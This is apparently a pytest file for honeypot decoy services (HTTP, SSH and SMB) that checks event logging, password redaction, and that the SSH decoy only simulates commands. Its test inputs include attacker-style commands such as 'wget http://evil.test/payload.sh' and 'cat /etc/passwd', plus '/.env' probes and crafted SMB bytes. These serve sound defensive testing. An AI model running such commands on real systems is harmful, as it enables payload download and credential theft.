"""Tests for HTTP, SSH, and SMB deception services and telemetry emission."""

from __future__ import annotations

import asyncio
import os
import subprocess
import sys
from pathlib import Path
from typing import Any

import asyncssh
import httpx
import pytest

PROJECT_ROOT = Path(__file__).resolve().parent.parent
if str(PROJECT_ROOT) not in sys.path:
    sys.path.insert(0, str(PROJECT_ROOT))

from backend.models import HoneypotEventIn
from honeypots import common
from honeypots.http_decoy import create_http_decoy_app
from honeypots.smb_decoy import start_smb_decoy
from honeypots.ssh_decoy import simulate_shell_command, start_ssh_decoy


@pytest.fixture()
def captured_backend_posts(
    monkeypatch: pytest.MonkeyPatch,
) -> list[tuple[str, dict[str, Any]]]:
    """Intercept outbound POST requests from honeypots.common.emit_event."""
    recorded: list[tuple[str, dict[str, Any]]] = []
    real_post = httpx.AsyncClient.post

    async def _mock_post(
        self: httpx.AsyncClient,
        url: str | httpx.URL,
        *args: Any,
        **kwargs: Any,
    ) -> httpx.Response:
        url_str = str(url)
        if url_str.endswith("/api/events"):
            recorded.append((url_str, kwargs["json"]))
            return httpx.Response(status_code=201, json={"status": "accepted"})
        return await real_post(self, url, *args, **kwargs)

    monkeypatch.setattr(httpx.AsyncClient, "post", _mock_post)
    return recorded


def test_http_decoy_admin_and_env_emit_valid_events(
    captured_backend_posts: list[tuple[str, dict[str, Any]]],
) -> None:
    app = create_http_decoy_app(bind_host="10.10.10.1", bind_port=8088)

    async def _run() -> None:
        transport = httpx.ASGITransport(app=app, client=("10.10.10.10", 51234))
        async with httpx.AsyncClient(
            transport=transport,
            base_url="http://10.10.10.1:8088",
        ) as client:
            admin_resp = await client.get(
                "/admin",
                headers={"User-Agent": "curl/8.5.0"},
            )
            env_resp = await client.get(
                "/.env",
                headers={"User-Agent": "python-httpx/0.29"},
            )
            login_resp = await client.post(
                "/login",
                data={"username": "admin", "password": "synthetic-test-password"},
            )

        assert admin_resp.status_code == 401
        assert env_resp.status_code == 403
        assert login_resp.status_code == 401

    asyncio.run(_run())

    assert len(captured_backend_posts) == 3
    for url, payload in captured_backend_posts:
        assert url == "http://127.0.0.1:8000/api/events"
        parsed = HoneypotEventIn.model_validate(payload)
        assert parsed.honeypot_service == "http_decoy"
        assert parsed.target_ip == "10.10.10.1"
        assert parsed.target_port == 8088
        assert parsed.source_ip == "10.10.10.10"

    assert captured_backend_posts[0][1]["details"]["path"] == "/admin"
    assert captured_backend_posts[0][1]["details"]["status_code"] == 401
    assert captured_backend_posts[1][1]["details"]["path"] == "/.env"
    assert captured_backend_posts[1][1]["details"]["status_code"] == 403
    assert captured_backend_posts[2][1]["event_type"] == "http_credential_probe"
    assert captured_backend_posts[2][1]["details"]["credentials"] == {
        "username": "admin",
        "password": "[REDACTED]",
        "password_redacted": True,
        "password_length": len("synthetic-test-password"),
    }


def test_ssh_shell_simulates_commands_without_host_execution(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    def _forbid(*args: Any, **kwargs: Any) -> Any:
        raise AssertionError("Host OS command execution is strictly forbidden")

    monkeypatch.setattr(subprocess, "run", _forbid)
    monkeypatch.setattr(subprocess, "Popen", _forbid)
    monkeypatch.setattr(subprocess, "check_output", _forbid)
    monkeypatch.setattr(os, "system", _forbid)

    out_whoami, cwd, should_exit = simulate_shell_command("whoami")
    assert out_whoami.strip() == "root"
    assert cwd == "/root"
    assert should_exit is False

    out_passwd, _, _ = simulate_shell_command("cat /etc/passwd")
    assert "root:x:0:0:" in out_passwd
    assert "billing:x:1001:1001:" in out_passwd

    out_wget, _, _ = simulate_shell_command("wget http://evil.test/payload.sh")
    assert "http://evil.test/payload.sh" in out_wget
    assert "'payload.sh' saved" in out_wget

    out_exit, _, should_exit = simulate_shell_command("exit")
    assert "logout" in out_exit
    assert should_exit is True


def test_ssh_decoy_emits_login_and_command_events(
    captured_backend_posts: list[tuple[str, dict[str, Any]]],
) -> None:
    async def _run() -> None:
        server = await start_ssh_decoy(host="127.0.0.1", port=0)
        port = server.sockets[0].getsockname()[1]
        try:
            async with asyncssh.connect(
                "127.0.0.1",
                port=port,
                username="attacker",
                password="synthetic-password",
                known_hosts=None,
            ) as conn:
                result = await conn.run("whoami", check=True)
                assert result.stdout.strip() == "root"
            await asyncio.sleep(0.05)
        finally:
            server.close()
            await server.wait_closed()

    asyncio.run(_run())

    assert len(captured_backend_posts) == 2
    login_event = HoneypotEventIn.model_validate(captured_backend_posts[0][1])
    cmd_event = HoneypotEventIn.model_validate(captured_backend_posts[1][1])

    assert login_event.event_type == "ssh_login_attempt"
    assert login_event.details["username"] == "attacker"
    assert "password" not in login_event.details
    assert login_event.details["password_redacted"] is True
    assert login_event.details["password_length"] == len("synthetic-password")
    assert login_event.details["session_id"]

    assert cmd_event.event_type == "ssh_command"
    assert cmd_event.details["command"] == "whoami"
    assert cmd_event.details["session_id"] == login_event.details["session_id"]
    assert cmd_event.details["timestamp"]


def test_smb_decoy_extracts_share_probe_and_emits_event(
    captured_backend_posts: list[tuple[str, dict[str, Any]]],
) -> None:
    async def _run() -> None:
        server = await start_smb_decoy(host="127.0.0.1", port=0)
        port = server.sockets[0].getsockname()[1]
        try:
            reader, writer = await asyncio.open_connection("127.0.0.1", port)
            smb_probe_bytes = (
                b"\x00\x00\x00\x45\xffSMB\x75\x00\x00\x00\x00"
                b"\\\\10.10.10.1\\Billing\x00IPC$\x00"
            )
            writer.write(smb_probe_bytes)
            await writer.drain()
            writer.write_eof()
            await reader.read()
            writer.close()
            await writer.wait_closed()
        finally:
            server.close()
            await server.wait_closed()

    asyncio.run(_run())

    assert len(captured_backend_posts) == 1
    url, payload = captured_backend_posts[0]
    assert url == "http://127.0.0.1:8000/api/events"

    parsed = HoneypotEventIn.model_validate(payload)
    assert parsed.honeypot_service == "smb_decoy"
    assert parsed.event_type == "smb_probe"
    assert "Billing" in parsed.details["shares"]
    assert "IPC$" in parsed.details["shares"]
    assert any("10.10.10.1\\Billing" in s for s in parsed.details["extracted_strings"])


def test_emit_event_logs_warning_when_backend_unreachable(
    monkeypatch: pytest.MonkeyPatch,
    caplog: pytest.LogCaptureFixture,
) -> None:
    class FailingClient:
        def __init__(self, *args: Any, **kwargs: Any) -> None:
            pass

        async def __aenter__(self) -> FailingClient:
            return self

        async def __aexit__(self, *args: Any) -> None:
            return None

        async def post(self, url: str, json: dict[str, Any], **kwargs: Any) -> Any:
            raise httpx.ConnectError("connection refused")

    monkeypatch.setattr(common.httpx, "AsyncClient", FailingClient)

    event = HoneypotEventIn(
        source_ip="10.10.10.10",
        target_ip="10.10.10.1",
        target_port=4450,
        honeypot_service="smb_decoy",
        event_type="smb_probe",
    )

    with caplog.at_level("WARNING"):
        ok = asyncio.run(common.emit_event(event))

    assert ok is False
    assert "Backend unreachable" in caplog.text
